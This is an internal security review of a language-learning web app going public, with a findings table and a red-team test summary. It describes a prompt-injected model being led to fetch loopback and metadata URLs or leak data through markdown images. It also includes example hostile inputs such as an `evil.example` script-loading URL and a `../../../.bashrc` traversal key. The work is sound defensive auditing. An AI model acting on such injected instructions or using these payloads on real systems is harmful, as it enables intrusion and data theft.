# Web security review: what changes when the app has a public address

Date: 2026-11-09. Decision: E92. Context: [plans/always-on-server.md](../plans/always-on-server.md), route W (the app at its own address behind a sign-in).

## Question

If Lanna is served on the internet behind a sign-in, what can a stranger, a hostile web page, or a prompt-injected model reach, and what does it cost to close each path?

## Method

I read every server-side network call, every route that takes a body or an id, every place a key or an upstream error could reach the page, the response headers, the subscription controls and the dependency audit. Each fix has a test; the CSP was checked in a production build in Chromium. The sign-in and the gate (`proxy.ts`, `src/server/remote-access*.ts`) are on another branch and are not reviewed here.

## Findings

Severity assumes the app is reachable from the internet behind a sign-in.

| # | Finding | Severity | Status | Evidence |
| --- | --- | --- | --- | --- |
| 1 | `web_fetch` and `web_fetch_pdf` fetched any URL the model chose. A page the model had read could make it fetch `http://127.0.0.1:3010/api/...` (this computer passes the gate without a sign-in, E21), or a cloud metadata address, and the result went back to the model. | High | Fixed: `safeFetch` | `tests/safe-fetch.test.ts`: 88 cases for addresses, redirects, pinning, caps; the two tools refuse loopback and metadata |
| 2 | Both tools read the whole body before checking its size (the check used `Content-Length` only), so a large or compressed response could exhaust memory. | Medium | Fixed: streamed, decoded-size cap | gzip bomb of 5 MB in under 10 KB is stopped |
| 3 | A caption track address from YouTube's player response was fetched from whatever host it named. | Low | Fixed: only `youtube.com/api/timedtext` | `isYouTubeCaptionUrl` test |
| 4 | The browser fallback that draws a model-written SVG ran its script with network access on the server's machine. It runs only when the native renderer fails. | Medium | Fixed: script off, requests only to `file:`, `data:`, `about:` | Type-checked and reviewed. Not run: it needs Chrome and a failing SVG, and no test reaches it |
| 5 | Model-written markdown can load a remote image, which carries data out in its address. | Medium | Mitigated by the CSP | In Chromium, an image, fetch, socket, frame and script to another host are all blocked |
| 6 | No cap on request bodies: a 10 MB message to the tutor would have gone on to a paid model, and oversized JSON failed with a parse error. | Medium | Fixed: 413 per route by `Content-Length` | `tests/body-limits.test.ts`, plus a test that fails when a route skips the check |
| 7 | Seven places passed a provider's raw error body (200 characters) to the page. A provider that echoed the authorization header would have shown the key. | Low | Fixed: `redactSecrets` | Test with a provider that echoes the key; fails without the fix |
| 8 | The ChatGPT, Copilot and Grok controls check the browser's origin, which is not a login, and the status call returns the account's email. Their credential files sit beside `auth.json`. | High on a public address | Fixed: all controls answer 403 while `LANNA_PUBLIC_HOST` is set | `tests/subscriptions-public-host.test.ts`. Existing connections keep working for the model slots; delete the files on a public server |
| 9 | Response headers: none of the usual ones, and no CSP. | Medium | Fixed in `next.config.ts` | Headers read from a production server; 16 pages load with no violations |
| 10 | `script-src` allows inline script. | Medium | Open | Next's hydration scripts are inline and a static header cannot hold a nonce. Needs `proxy.ts` |
| 11 | A request from this computer's own address passes the gate with no sign-in (E21). On a VPS, any other process or container that can reach `127.0.0.1:3010` can use the whole API. | High on a shared server | Open, outside this branch | Design of the gate. Bind the app where nothing else reaches it, or add a secret header from the reverse proxy |
| 12 | Path traversal through an id, name or segment. | None found | Pinned by a test | 12 hostile ids against 51 route and method combinations, plus the voice and language of a clip; every store checks its ids with a strict pattern |
| 13 | Model-written Mermaid and markdown injected into the page. | None found | Reviewed | 7 Mermaid payloads and 11 markdown payloads: the renderers escape `<`, `>` and quotes, and drop `javascript:` and `data:` links. Model SVG is shown as an image, which runs no script |
| 14 | Keys: `GET /api/keys` shows the last four characters and the length of each key, and a plain setting (the Azure region) in full. | Info | Accepted | `tests/secrets-leak.test.ts` calls every GET route with fake keys seeded |
| 15 | `GET /api/storage` returns absolute paths on the server. | Low | Accepted | Behind the sign-in; reveals the folder layout only |
| 16 | The Azure speech region is part of a host name. | None | Already checked | `^[a-z0-9]{4,40}$` in `azureKeys` |
| 17 | Dependency advisories, see below. | Mixed | Accepted, with reasons | `npm audit --omit=dev` |
| 18 | `safeFetch` let through an IPv6 address that carries a private IPv4 address in the IPv4-translated form `::ffff:0:a.b.c.d` ([RFC 2765](https://www.rfc-editor.org/rfc/rfc2765#section-2.1), used by SIIT), so a name resolving to `::ffff:0:7f00:1` reached this computer on a network that translates. The documentation block `3fff::/20` ([RFC 9637](https://www.rfc-editor.org/rfc/rfc9637)) and the SRv6 block `5f00::/16` ([RFC 9602](https://www.rfc-editor.org/rfc/rfc9602)) were not blocked either. | Low | Fixed: the IPv4 address inside the translated form is checked like any other; both blocks refused | Red-team suite, "an address written another way" |
| 19 | `safeFetch` carried `Authorization`, `Cookie` and `Proxy-Authorization` to whatever origin a redirect named. No caller passes them today, so nothing leaked; the first one that did would have sent its key to the redirect's host. | Low, latent | Fixed: dropped when a redirect changes origin, kept on the same origin, as the [Fetch standard](https://fetch.spec.whatwg.org/#http-redirect-fetch) does for `Authorization` | Red-team suite, "redirects" |
| 20 | `public/declare/host.html` booted the program its `w` parameter named, wherever it was opened. Opened as a page of its own, `/declare/host.html?w=https://evil.example/p` ran another site's code at Lanna's origin, where every API answers this computer without a sign-in. It also posted to `*` and took messages from any window. | High under `next dev`, which is how the PC runs the app; Low in a production build, where the page's CSP limits `connect-src` to this origin | Fixed: boots only inside a sandboxed frame (opaque origin), only programs under `/api/declare-widget/` on this origin, and posts to and accepts messages from Lanna's origin only | Red-team suite, "the Declare widget host page": 10 cases, with the chat's own boot and drill data still working |
| 21 | `GET /api/learner-images?file=` served any file in the sent-files folder, which also holds the learner's PDFs, and followed a symbolic link planted there to anywhere on disk. | Low | Fixed: only names the upload code writes (an image extension, no device names), regular files only, served with `nosniff` | Red-team suite, "learner images" |
| 22 | Restoring from the R2 bucket wrote each file at `path.join(data, key)`. A key such as `chats/../../../.bashrc` in the bucket wrote outside the data folder; on the PC, inside the checkout the dev server reloads from. | Medium (needs write access to the bucket) | Fixed: a key with an empty, `.` or `..` part, a backslash, a colon or a leading `/` is left out of the plan, and the write checks the target stays inside the data folder | Red-team suite, "restoring a backup": 10 hostile keys, nothing written outside |
| 23 | With `LANNA_PUBLIC_HOST` set, a request through the public proxy that named a tailnet host (`Host: pc.tail1234.ts.net`) got the Tailscale rules instead of the public ones. With Tailscale access on, a stranger reached the pairing page and API instead of the sign-in, and a paired device's writes skipped the exact-Origin check. | Medium | Fixed: a request carrying the proxy secret takes the public rules whatever host it names; a phone that comes in over the tailnet carries no secret and still pairs | Red-team suite, "the public address cannot be talked into the tailnet rules"; `tests/web-access.test.ts` |
| 24 | The container listens on `HOSTNAME=0.0.0.0`, and the gate judges "this computer" by the Host header and the absence of proxy headers (finding 11). Anything that reaches the published port directly, without the reverse proxy, passes as this computer. | Info | Documented | `compose.yaml` publishes the port on `127.0.0.1` only, and public mode requires the proxy secret |
| 25 | The pairing redirect in `proxy.ts` builds its `Location` from the request's `Host`. | Info | Accepted | Only reached for names the gate already accepted (loopback and tailnet); the response is `no-store` |
| 26 | The desktop secret check returns early when the lengths differ, which reveals the length of the secret. | Info | Accepted | The secret is 64 hex characters by construction; the length is public in the code |
| 27 | The container image shipped Chromium (719 MB), which nothing in the server has started since the browser helper was removed (`e90ca38a`, 2026-11-16): unused attack surface that needs its own security updates. | Low | Fixed: removed from the image | `scripts/boot-check.mjs --image-checks` checks Chromium only when `CHROME_PATH` names one |
| 28 | Model-written SVG (Mermaid output, sketch bodies, icons). | None found | Hardened: one allowlist sanitizer, `src/core/svg-sanitize.ts`, on the Mermaid output | 30 hostile SVG payloads, 11 hostile Mermaid charts, hostile sketch bodies and every icon path; all already escaped before the sanitizer |
| 29 | The sign-in and pairing throttles, the password and secret comparisons, and ids for audio, covers and note pictures. | None found | Pinned by a test | Rotating addresses hit the global limit, a pairing code is retired after 5 wrong guesses, hostile ids get 400 or 404 |

## Red-team pass, 2026-12-07

`tests/security-redteam.test.ts` attacks four areas with 208 cases: SSRF against `safeFetch` (70), XSS and SVG injection into the four `dangerouslySetInnerHTML` sinks and the Declare widget host (84), path traversal on uploads, media and backup restore (28), and the gate's auth, CSRF, header spoofing and brute-force limits in local, Tailscale and public modes (26). Run against `main` at `c7a0f2dc`, 177 cases run (the 31 for the new sanitizer need its module) and 19 fail: 3 SSRF, 10 XSS, 5 path traversal and 1 auth, each one of findings 18 to 23. With the fixes, all 208 pass. The suite stays in the repo so a regression fails the tests.

Two things the suite showed are by design and are not findings: `X-Forwarded-For` is not treated as a sign of a proxy, because Next fills it in for every request, and the `Headers` API trims a trailing space, so a secret with one appended still matches.

## Request body caps

| Kind | Limit | Routes |
| --- | --- | --- |
| JSON | 256 KB | every route that reads JSON and is not listed below |
| Prompt | 512 KB | `PUT /api/settings/prompts/*` |
| Cheatsheet | 1 MB | cheatsheet create, replace and add (the text also stops at 200,000 characters) |
| Import | 4 MB | `POST /api/watch/discover` (a YouTube history or subscription list) |
| Recording | 8.25 MB | `/api/stt`, `/api/speak`, `/api/pronounce` (the recording itself stops at 8 MB) |
| Subscription controls | 16 KB | their own check |
| Pairing | not changed | the pairing routes belong to the sign-in branch |

The limit is read from `Content-Length`. A body sent without a length is cut off by Next's request buffer (`proxyClientMaxBodySize`, now set to 10 MB) and should be refused by the reverse proxy first.

## The content security policy

Enforced in a production build only, so `next dev` keeps working:

- `default-src 'self'`; `connect-src 'self'` and Deepgram's dictation socket; `frame-src` YouTube's player hosts; `img-src` this origin, `data:`, `blob:`, YouTube thumbnails and Google's avatar hosts; `object-src 'none'`; `base-uri`, `form-action` this origin; `frame-ancestors 'none'`.
- `script-src` and `style-src` allow inline code (finding 10).

Checked in a production build in Chromium 153, with the sandbox's data folder:

- Sixteen pages (Today, Curriculum, Review, a lesson, Blitz, Listen, Read, Watch, Speak, Speed, Words, Grammar, Progress, Milestones, Mistakes, Sources) load with no violation. Typing and clicking in two lessons add none.
- Negative controls are blocked: an image, a `fetch`, a WebSocket, an iframe and a script, each to another host. Another page cannot frame the app.
- The microphone opens, the dictation worklet loads, and a blob URL plays.

Not exercised: YouTube's player (the sandbox cannot reach YouTube, so the `iframe_api` script and the embed never loaded; if Watch shows a blank player after this ships, add the host the browser console names to `script-src` or `frame-src`), Deepgram's socket, and Google avatar images.

One thing seen on the way, not caused by this change as far as I can tell: React reports a hydration mismatch (#418) now and then on Today, Review and Watch in a production build. With the policy removed it still happened on Today and Review. On Watch it appeared in 9 of 54 loads with the policy and 0 of 37 without; the two ways of loading differ in how the response is delivered, so this does not show the policy is the cause. If it appears on Watch after this ships, remove the CSP header first and look again.

## What a public deployment must switch off or protect

- The subscription sign-ins: off while `LANNA_PUBLIC_HOST` is set. Delete `subscriptions.json` from the server.
- The Electron bridges (the YouTube sign-in window, cache clearing, fonts, the desktop secret): they exist only inside the desktop window and are not reachable from a browser. A server has no Electron, so nothing to switch off.
- `POST /api/reset` moves the learner's progress into backups; `GET /api/storage` lists server paths. Both are behind the sign-in.
- The reverse proxy: `client_max_body_size 10m`, HTTPS, and the app bound to `127.0.0.1` on a port no other service on the machine uses.
- Keys in the environment of the service: use `auth.json` on a volume, and keep `.env.local` out of the image.

## Dependencies

`npm audit --omit=dev` lists nine advisories: 1 critical, 5 high, 3 low. None was fixed here (`npm audit fix` was not run).

| Package | Severity | Reached how | Verdict |
| --- | --- | --- | --- |
| `dompurify` ≤ 3.4.16 | critical | was through `mermaid`, through `streamdown` | Gone. Mermaid left the app in `884cd298` (2026-11-07); dompurify left `package-lock.json` in `89c97b92` (2026-11-08). Confirm with `npm audit --omit=dev` |
| `puppeteer-core`, `chromium-bidi`, `zod` < 4.6.6 | high | the headless browser | Validates messages from the local browser, not from a user |
| `undici` 7.x | high | provider clients (`openai`) | A denial of service by a malicious server; the providers are fixed hosts |
| `source-map-js` | high | the stylesheet build | Build time only |
| `streamdown` | low | as above | Not reached |

## Not verified

- YouTube's player, Deepgram's socket and Google avatars under the policy.
- The SVG fallback in a real browser.
- `Content-Length` is checked, but a chunked body was not tested against the real server.
- The time `safeFetch` takes against a real DNS and a real site: the tests use a stub for names and a local socket for the pinned connection.
- The proxy environment: `safeFetch` connects directly and does not use `HTTPS_PROXY`.
